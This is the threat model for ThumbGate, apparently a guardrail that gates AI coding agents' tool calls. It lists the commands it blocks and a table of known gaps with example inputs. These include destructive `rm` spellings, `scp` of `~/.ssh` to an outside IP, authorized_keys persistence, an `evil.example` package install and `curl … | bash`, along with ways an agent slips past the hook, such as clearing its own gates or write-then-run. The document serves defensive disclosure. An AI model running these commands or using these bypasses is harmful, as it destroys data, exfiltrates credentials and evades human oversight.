# ThumbGate Threat Model

ThumbGate is a **policy + learning layer** for AI coding agents, enforced through PreToolUse
hooks and MCP gates. This document states plainly **what that layer enforces** and — just as
importantly — **what it does not, and what you must pair it with**. A guardrail you can't reason
about is a guardrail you can't trust, so we publish the limits, not just the features.

## What ThumbGate is

A local-first interception layer between an AI coding agent (Claude Code, Cursor, Codex, Gemini
CLI, Amp, Cline) and its tool calls. On each call it can **allow / warn / block** based on policy
plus learned rules, and it captures corrections (👍/👎) and promotes them into prevention rules.

## Default posture and known gaps (main, December 15, 2026)

Checked through the real PreToolUse hook (`thumbgate gate-check`) on a clean install of main, default mode, with a separate session per case. To reproduce a row, send the command as `{"tool_name":"Bash","tool_input":{"command":"<command>"}}` to `thumbgate gate-check`. Nothing is executed.

**Design.** The allow, warn or deny decision is made by code that matches the tool call. It does not ask a model and it does not change with the conversation. That is the property CrowdStrike's [OpenClaw research](https://www.crowdstrike.com/en-us/blog/crowdstrike-openclaw-research-exposes-llm-self-enforced-security-limitations/) recommends ("programmatic enforcement as a separate and dedicated guardrail system") and that NIST's [agent identity design tenets](https://www.nist.gov/blogs/cybersecurity-insights/design-tenets-agent-identity-management-systems) call separation of policy from reasoning and deterministic access decisions.

**Denied by default** (verified): force-push in several spellings and push to a protected branch, `git reset --hard`, `git clean -fdx`, `rm -rf` on home or root, `find / -delete`, `DROP TABLE`, `DROP DATABASE`, `terraform destroy`, `kubectl delete`, `aws s3 rm`, `docker system prune -a`, AWS access keys and GitHub tokens in commands and file writes, reads of `~/.ssh` and `~/.aws/credentials`, and attempts to kill, uninstall or reconfigure ThumbGate from inside the agent.

**Warns by default, denies in strict mode** (`THUMBGATE_STRICT_ENFORCEMENT=1`): download-and-run, reverse shells, production deploys, `npm publish`, `git commit --no-verify`, and a command you gave a 👎.

**Not caught today.** Each row has a public issue. Order of attack: [#6359](https://github.com/IgorGanapolsky/ThumbGate/issues/6359).

| Gap | Example input | Default result | Issue |
|---|---|---|---|
| Matching runs on the raw command string | `rm -r -f /`, `D=~; rm -rf "$D"`, `(cd /tmp && rm -rf ~)` | Warns, runs | [#6337](https://github.com/IgorGanapolsky/ThumbGate/issues/6337) |
| Destructive SQL | `psql -c "TRUNCATE orders"`, `psql -c "DELETE FROM users"` | Allowed | [#6339](https://github.com/IgorGanapolsky/ThumbGate/issues/6339) |
| AWS secret access key | `export AWS_SECRET_ACCESS_KEY=...` | Allowed | [#6340](https://github.com/IgorGanapolsky/ThumbGate/issues/6340) |
| Non-shell tools | a generic MCP tool running `DROP TABLE`, `Write` to `~/.zshrc` | Allowed | [#6341](https://github.com/IgorGanapolsky/ThumbGate/issues/6341) |
| Agent clears its own gates | `thumbgate unblock <gate> --reason x` | Allowed | [#6342](https://github.com/IgorGanapolsky/ThumbGate/issues/6342) |
| Warn instead of deny | most checks outside the denied list | Warns, runs | [#6343](https://github.com/IgorGanapolsky/ThumbGate/issues/6343), [#6344](https://github.com/IgorGanapolsky/ThumbGate/issues/6344) |
| Credential stores | `gh auth token`, `op item get X --reveal`, `security find-generic-password -w` | Allowed | [#6345](https://github.com/IgorGanapolsky/ThumbGate/issues/6345) |
| Exfiltration | `scp -r ~/.ssh user@203.0.113.9:/tmp` | Allowed | [#6346](https://github.com/IgorGanapolsky/ThumbGate/issues/6346) |
| Persistence | `git config --global core.hooksPath /tmp/hooks`, appending to `~/.ssh/authorized_keys` | Allowed | [#6348](https://github.com/IgorGanapolsky/ThumbGate/issues/6348) |
| Agent and MCP client config writes | `Write` to `~/.cursor/mcp.json` | Allowed | [#6349](https://github.com/IgorGanapolsky/ThumbGate/issues/6349) |
| Supply-chain installs | `npm install https://evil.example/pkg.tgz`, `npm config set registry http://...` | Allowed | [#6351](https://github.com/IgorGanapolsky/ThumbGate/issues/6351) |

**Known false alarms.** Strict mode flags some harmless commands such as `chmod +x scripts/build.sh`, and a plain `echo` that contains a force-push string is denied by default.

**Fail mode.** A missing gate runtime fails open by default. `THUMBGATE_FAIL_MODE=closed` refuses the call instead ([#6370](https://github.com/IgorGanapolsky/ThumbGate/pull/6370)). Making closed the default is tracked in [#6338](https://github.com/IgorGanapolsky/ThumbGate/issues/6338).

**What we do not claim.** ThumbGate is not NIST compliant, not NIST certified, and not endorsed or recommended by CrowdStrike. NIST has not published an agentic control overlay yet, so nobody can honestly claim compliance with one. ThumbGate does not prevent prompt injection. It limits what an injected agent can do at the tool-call boundary, for the patterns it knows. Treat it as one layer on top of a containment boundary, below.

Guidance we read while setting the default policy: NIST [design tenets for agent identity management](https://www.nist.gov/blogs/cybersecurity-insights/design-tenets-agent-identity-management-systems), [SP 800-53 Rev. 5](https://csrc.nist.gov/pubs/sp/800/53/r5/upd1/final), CrowdStrike [OpenClaw research](https://www.crowdstrike.com/en-us/blog/crowdstrike-openclaw-research-exposes-llm-self-enforced-security-limitations/), [SANDWORM_MODE](https://www.crowdstrike.com/en-us/blog/denying-the-worm-sandworm-mode-and-ai-toolchain-supply-chain-attacks/) and [agentic tool chain attacks](https://www.crowdstrike.com/en-us/blog/how-agentic-tool-chain-attacks-threaten-ai-agent-security/). "Aligned with" means we read them and built toward them. It does not mean certified.

## The enforcement boundary (the key distinction)

ThumbGate enforces at the **tool-call boundary** — the call the agent hands to the host. It is a
**policy and observability layer, not a containment boundary.** It decides on the *visible* call;
it does not own the OS, the filesystem, or the network.

### What the hook DOES enforce (policy layer)

- **Known-bad pattern gates** on the visible call — e.g. recursive `chmod`, destructive `rm`
  shapes, and dependency/typosquat installs (`slopsquat-guard`).
- **MCP-profile privilege-escalation detection** — flags a call that jumps outside the agent's
  declared tool allowlist (`agent-security-hardening`).
- **Task scope** — `allowedPaths` / `protectedPaths` for the current task. *Advisory at the hook
  layer:* it can deny a Write it sees; it cannot stop a process the OS still permits.
- **Claw-style gates** — dynamic-tool creation, screen/UI, identity, filesystem, and hybrid
  local/cloud escalation checks.
- **Claim / evidence gates** — block "done / deployed / merged" claims until paired evidence
  exists (the system governs its own agents, too).
- **Learning** — every caught mistake/correction is promoted to a rule, so a bypass caught once is
  denied next time instead of relearned.

### What the hook does NOT contain (honest limits)

A PreToolUse hook evaluates the call it is given. It therefore **cannot, by itself, stop execution
that happens one layer down** from the observed call:

- `curl … | bash` / `wget … | sh` — payload fetched and executed inside one approved call.
- **Write-then-run** — write an allowed helper script, then execute it.
- **Package-script wrappers** — `npm/pnpm/yarn run <script>` where the script does the real work.
- **Subprocess / process handoff** — work delegated to a process the hook never sees.
- **Network egress** the hook is not positioned to observe.

If your threat model includes a capable or adversarial agent, **a hook alone is insufficient.**
This is a property of the layer, not a defect to patch away — interception at the tool boundary is
the wrong place for containment.

## Recommended architecture: policy layer **on top of** a containment boundary

ThumbGate is strongest paired with an OS/sandbox boundary that owns what the hook cannot:

- an **allowlisted working directory** and a **minimal set of writable paths**;
- a **process boundary** (no unsupervised subprocess escape);
- a **network boundary** (egress allowlist) that treats package registries, proxies,
  and Hugging Face hosts as **hops, not trust boundaries** — GitLab's 2026-09 analysis
  showed an allowlisted package proxy became the sandbox escape path. Independent
  auth is still required; `STATIC_ALLOW` on `registry.npmjs.org` is not a credential
  destination. Writes consumed by hooks/CI/MCP are **trust handoffs**, not
  sandbox-contained execution (`allowlist-bridge-honesty`).

> **Containment (sandbox)** = what the agent physically *can* do.
> **ThumbGate (policy + learning)** = what the agent is *allowed* to do, and what it learns not to
> repeat.

You want both. ThumbGate does not replace seccomp/containers/VM isolation or Claude Code's own
sandbox — it makes the policy *on top of* those boundaries learnable and auditable. The
`stateful-helper-script-bypass` gate additionally **correlates helper-script and `package.json`
writes with later risky execution**, and blocks the common indirection chains it can see —
`curl … | bash`, `chmod +x` → execute, write-then-run, and package-script (`npm run …`) wrappers.
That is defense-in-depth that catches the obvious bypasses; it is **never** a substitute for the
containment boundary, because a determined agent can still reach execution paths the hook never
observes.

## Reporting a bypass

Found a way around a gate? That is exactly the contribution we want. Open a
[GitHub issue](https://github.com/IgorGanapolsky/ThumbGate/issues), or a private
[security advisory](https://github.com/IgorGanapolsky/ThumbGate/security/advisories/new) for
sensitive reports. Reported bypasses get promoted into prevention rules.
